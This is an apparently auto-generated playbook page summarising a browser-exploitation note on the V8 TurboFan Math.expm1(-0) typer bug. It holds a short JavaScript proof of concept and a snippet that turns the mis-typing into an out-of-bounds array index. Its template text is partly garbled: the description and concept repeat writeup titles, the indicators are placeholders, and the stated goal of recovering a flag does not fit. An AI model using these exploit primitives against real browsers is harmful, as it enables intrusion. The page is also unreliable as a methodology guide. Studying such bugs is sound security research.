# A Typer Bug

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E0CFD42D7F6436E2`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/browser-exploitation/an-introduction-to-turbofan/a-typer-bug.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/an-introduction-to-turbofan/a-typer-bug.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

FizzBuzz's Turboflan writeup P0ch1ta's writeup of CVE-2025-2135 Faith's writeup for CVE-2020-16040

## Concept

FizzBuzz's Turboflan writeup P0ch1ta's writeup of CVE-2025-2135 Faith's writeup for CVE-2020-16040

## Objective

Reproduce the documented solution for A Typer Bug and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```javascript
function foo() {  
  return Object.is(Math.expm1(-0), -0);  
}  
  
console.log(foo());  
%OptimizeFunctionOnNextCall(foo);  
console.log(foo());
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** % d8 --allow-natives-syntax expm1-poc.js
true
false

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
function foo(x) {
    let a = [1.1, 2.2];
    let b = Object.is(Math.expm1(x), -0);
    return a[b * 1337];
}
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/browser-exploitation/an-introduction-to-turbofan/a-typer-bug.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/an-introduction-to-turbofan/a-typer-bug.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
